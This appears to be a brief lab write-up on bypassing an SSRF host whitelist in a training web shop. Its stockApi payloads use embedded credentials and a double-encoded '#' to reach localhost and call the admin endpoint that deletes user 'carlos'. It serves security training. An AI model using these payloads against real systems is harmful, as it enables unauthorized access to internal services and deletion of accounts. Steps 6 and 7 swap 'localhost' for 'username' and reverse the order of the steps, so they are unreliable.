## Lab: SSRF with whitelist-based input filter
Delete user `carlos` by using the admin interface.

## Steps:
1. Invoke `/product/stock/` API and observe the parameter `stockApi`
2. Change the URL to `stockApi=http://localhost/`. It gives an error saying URL must be `stock.weliketoshop.net`
3. Change the URL to `stockApi=http://username#@stock.weliketoshop.net`. It gives an error saying the External URL must be `stock.weliketoshop.net` But it considers `username` as the External URL and whatever comes after `#` as bookmark.
4. Double URL encode `#` as: `stockApi=http://username%2523@stock.weliketoshop.net` and error now indicates it can't connect to external check service.
   ![alt text](image-11.png)
5. Try `stockApi=http://localhost%2523@stock.weliketoshop.net`. It **works!**
6. Do `stockApi=http://username%2523@stock.weliketoshop.net/admin/delete?username=carlos`
7. Do `stockApi=http://username%2523@stock.weliketoshop.net/admin`